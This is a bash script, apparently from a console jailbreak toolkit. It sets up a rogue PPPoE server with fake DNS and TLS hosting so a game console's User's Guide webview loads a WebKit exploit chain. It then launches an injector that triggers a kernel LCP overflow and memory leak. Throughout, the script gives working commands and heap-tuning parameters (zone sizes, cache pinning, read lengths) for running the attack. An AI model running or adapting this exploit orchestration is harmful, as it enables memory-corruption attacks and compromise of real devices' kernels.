#!/bin/bash
# serve_ppp.sh - serve the galberik WebKit chain to the console over PPPoE.
#
# PPPoE *is* the console's network: we are its ISP, so the User's Guide webview
# and the sppp_lcp_RCR (N1) overflow travel the same link. The leak itself is a
# local getsockopt, so it survives the overflow briefly disrupting LCP.
#
# Brings up a real ppp0 to the console via rp-pppoe `pppoe-server` (+ pppd for a
# stable link), then runs galberik's own host.py for DIRECT TLS + fakedns on the
# ppp0 host IP. host.py is already direct TLS, so unlike older setups
# we do NOT need static_host.py/probe_redirect.py/iptables-redirect - any proxy
# hop shifts the FontFace staging heap and kills the chain.
#
# Once the webview is up and has sprayed pktopts victims, fire the injector in a
# second terminal (254-zone for the pktopts pointer-completion read):
#     sudo python3 pppoe/leak.py --inject --iface eno1 --n <254-zone-count> --leak-buf1 0x7f
#
# Install once:  sudo pacman -S rp-pppoe      # provides pppoe-server (pppd present)
# Run:           sudo ./pppoe/serve_ppp.sh
# Ctrl-C tears everything down (pppoe-server, host.py, iptables rule, ufw rule).
set -u
cd "$(dirname "$0")/.."            # galberik-userland root (host.py lives here)

IFACE="${IFACE:-eno1}"
PPP_LOCAL="${PPP_LOCAL:-10.64.0.1}"     # ppp0 host IP (console's DNS + HTTPS origin)
PPP_REMOTE="${PPP_REMOTE:-10.64.0.2}"   # IP handed to the console
HOST_PORT="${HOST_PORT:-443}"           # host.py HTTPS port; !=443 adds a 443->HOST_PORT redirect
OPTS="pppoe/ppp/pppoe-server-options"

# Auto-inject: watch host.log for the webview's "sprayed + holding" beacon and
# fire leak.py --inject automatically. Opt-in so the plain serve stays passive.
# The marker is dedicated (N1_READY) so the single-socket self-test (N1PK) never
# trips it. The real spray payload must emit, after spraying AND while holding
# its pktopts sockets open:  beacon('N1_READY', 'n=<count> buf1=<aim>')
AUTO_INJECT="${AUTO_INJECT:-0}"
PHASE="${PHASE:-1}"                       # 1 = log-beacon trigger (landing); 2 = UDP-signal trigger (read-back)
SIGNAL_PORT="${SIGNAL_PORT:-9999}"       # phase-2: UDP port the webview signals before its nanosleep
INJECT_MARKER="${INJECT_MARKER:-beacon N1_READY}"
INJECT_MTAIL="${INJECT_MTAIL:-60}"       # LCP option tail -> UMA zone (malloc=4*mtail+6; 30<mtail<=62 => 254-zone)
INJECT_PIN="${INJECT_PIN:-2000}"         # invalid-frame spam to pin netisr UMA cache to CPU0 (phase2; 0 = off)
INJECT_BUF1="${INJECT_BUF1:-0x7f}"       # ip6opt hdrlen aim (OOB read len = buf1*8+8)
INJECT_ONCE="${INJECT_ONCE:-1}"          # fire once then stop watching (0 = re-arm each spray)
INJECT_COOLDOWN="${INJECT_COOLDOWN:-8}"  # seconds between fires when re-arming

log() { printf '[ppp-serve] %s\n' "$*"; }

# --- preflight ----------------------------------------------------------
[ "$(id -u)" = 0 ] || { echo "run with sudo: sudo ./pppoe/serve_ppp.sh" >&2; exit 1; }
command -v pppoe-server >/dev/null || {
  echo "pppoe-server missing - install rp-pppoe:  sudo pacman -S rp-pppoe" >&2; exit 1; }
command -v pppd >/dev/null || { echo "pppd missing" >&2; exit 1; }
for f in host.py certs/localhost.pem "$OPTS"; do
  [ -f "$f" ] || { echo "missing $f (run from galberik-userland root)" >&2; exit 1; }
done
ip link show "$IFACE" >/dev/null 2>&1 || { echo "iface $IFACE not found" >&2; exit 1; }
mkdir -p logs

RULE=( -t nat -A PREROUTING -s "$PPP_REMOTE" -p tcp --dport 443 -j REDIRECT --to-ports "$HOST_PORT" )
UNRULE=( -t nat -D PREROUTING -s "$PPP_REMOTE" -p tcp --dport 443 -j REDIRECT --to-ports "$HOST_PORT" )

PIDS=()
RULE_SET=0
UFW_ADDED=0
cleanup() {
  echo
  log "stopping..."
  for p in "${PIDS[@]:-}"; do kill "$p" 2>/dev/null; done
  [ "$RULE_SET" = 1 ] && iptables "${UNRULE[@]}" 2>/dev/null && log "iptables 443 rule removed"
  [ "$UFW_ADDED" = 1 ] && ufw delete allow in on ppp0 >/dev/null 2>&1 && log "ufw ppp0 rule removed"
  pkill -f "pppoe-server -I $IFACE" 2>/dev/null
  wait 2>/dev/null
  log "done."
  exit 0
}
trap cleanup INT TERM

# Fire the injector with params from the beacon line (n=/buf1=) if present, else env.
fire_injector() {
  local line="$1" mtail="$INJECT_MTAIL" buf1="$INJECT_BUF1"
  [[ "$line" =~ mtail=([0-9]+) ]] && mtail="${BASH_REMATCH[1]}"
  [[ "$line" =~ buf1=(0x[0-9a-fA-F]+|[0-9]+) ]] && buf1="${BASH_REMATCH[1]}"
  local args=(--inject --iface "$IFACE" --leak-buf1 "$buf1" --m-tail "$mtail")
  log "AUTO-INJECT: webview ready -> leak.py ${args[*]}"
  python3 pppoe/leak.py "${args[@]}" >>logs/inject.log 2>&1
  log "AUTO-INJECT: leak.py exited ($?); see logs/inject.log"
}

# Tail NEW host.log lines (‑n0 skips stale markers from a prior run) for the arm
# marker, then fire. Runs in the background; its PID joins the cleanup set.
watch_and_inject() {
  tail -n0 -F logs/host.log 2>/dev/null | while IFS= read -r line; do
    case "$line" in
      *"$INJECT_MARKER"*)
        fire_injector "$line"
        [ "$INJECT_ONCE" = 1 ] && { log "AUTO-INJECT: one-shot done; re-run or set INJECT_ONCE=0 to re-arm"; break; }
        sleep "$INJECT_COOLDOWN"
        ;;
    esac
  done
}

# Phase-2: block on the webview's UDP signal, then inject (fires inside its nanosleep).
# leak.py --wait-udp owns the blocking; we just (re)launch it per attempt.
udp_trigger_inject() {
  while :; do
    log "AUTO-INJECT(phase2): leak.py --wait-udp $SIGNAL_PORT --m-tail $INJECT_MTAIL --leak-buf1 $INJECT_BUF1 --pin $INJECT_PIN"
    python3 pppoe/leak.py --inject --iface "$IFACE" --wait-udp "$SIGNAL_PORT" \
      --m-tail "$INJECT_MTAIL" --leak-buf1 "$INJECT_BUF1" --pin "$INJECT_PIN" >>logs/inject.log 2>&1
    log "AUTO-INJECT(phase2): leak.py exited ($?); see logs/inject.log"
    [ "$INJECT_ONCE" = 1 ] && { log "AUTO-INJECT(phase2): one-shot done"; break; }
    sleep "$INJECT_COOLDOWN"
  done
}

# --- 1) PPPoE server: wait for the console, bring up ppp0 ----------------
log "starting pppoe-server on $IFACE ($PPP_LOCAL <-> $PPP_REMOTE)"
log "set the console network to PPPoE now (any username/password - auth is skipped)"
pppoe-server -I "$IFACE" -L "$PPP_LOCAL" -R "$PPP_REMOTE" -N 4 -O "$OPTS" -F \
  >>logs/ppp.log 2>&1 &
PIDS+=($!)

log "waiting for ppp0 (console must connect)..."
for i in $(seq 1 600); do
  if ip -4 addr show ppp0 2>/dev/null | grep -q "$PPP_LOCAL"; then
    log "ppp0 up: console linked"; break
  fi
  sleep 1
  [ "$i" = 600 ] && { echo "ppp0 never came up (check logs/ppp.log)" >&2; cleanup; }
done

# UFW default-denies inbound on the new ppp0 -> the console's DNS/HTTPS get dropped.
if ufw status 2>/dev/null | grep -q "Status: active"; then
  ufw allow in on ppp0 >/dev/null 2>&1 && UFW_ADDED=1 && log "ufw: allow in on ppp0"
fi

# Only redirect if host.py isn't bound straight on 443 (e.g. box nginx owns :443).
if [ "$HOST_PORT" != "443" ]; then
  if ! iptables -t nat -C PREROUTING -s "$PPP_REMOTE" -p tcp --dport 443 -j REDIRECT --to-ports "$HOST_PORT" 2>/dev/null; then
    iptables "${RULE[@]}" && RULE_SET=1 && log "iptables: $PPP_REMOTE:443 -> :$HOST_PORT"
  fi
fi
# No DNS REDIRECT: the console honors ms-dns ($PPP_LOCAL) and queries fakedns
# directly; a REDIRECT-to-self on the point-to-point ppp0 mangles the reply path.

# --- 2) galberik host.py: DIRECT TLS + fakedns bound to the ppp0 host IP --
log "starting host.py (direct TLS :$HOST_PORT + fakedns :53 on $PPP_LOCAL)"
# --no-log-file: host.py's own Tee would ALSO write logs/host.log, doubling every
# line; let this shell redirect own the file so each beacon appears once.
PS5_HOST_PORT="$HOST_PORT" python3 host.py --ip "$PPP_LOCAL" --port "$HOST_PORT" --no-log-file >>logs/host.log 2>&1 &
PIDS+=($!)

if [ "$AUTO_INJECT" = 1 ]; then
  if [ "$PHASE" = 2 ]; then
    udp_trigger_inject &
    PIDS+=($!)
    log "AUTO-INJECT armed (phase2): injector waits for the webview UDP signal on :$SIGNAL_PORT"
  else
    watch_and_inject &
    PIDS+=($!)
    log "AUTO-INJECT armed (phase1): watching logs/host.log for '$INJECT_MARKER'"
  fi
fi

cat <<EOF

  ppp0 is up and host.py is serving over the PPPoE link.
  On the console: Settings > Network > Set Up Internet Connection > PPPoE
                  (any username/password - auth is skipped). Connect.
                  Ignore an "Internet: Failed" test result; the link is up.
  Then open Settings > User's Guide (accept the certificate prompt).
  The chain loads over PPPoE and beacons into logs/host.log.

$( [ "$AUTO_INJECT" = 1 ] \
   && printf '  AUTO-INJECT is armed: leak.py fires automatically when the webview\n  beacons "%s" (it may pass n=/buf1= to override the injector params).' "$INJECT_MARKER" \
   || printf '  Then, in a SECOND terminal, fire the N1 injector once the webview has sprayed:\n     sudo python3 pppoe/leak.py --inject --iface %s --leak-buf1 0x7f --m-tail 60\n  (--m-tail 60 lands the overflow in the 254-zone; or re-run this with AUTO_INJECT=1\n   to fire automatically on the N1_READY beacon from the spray payload.)' "$IFACE" )

  Ctrl-C here tears down pppoe-server, host.py, the watcher, and any iptables/ufw rule.
EOF
wait
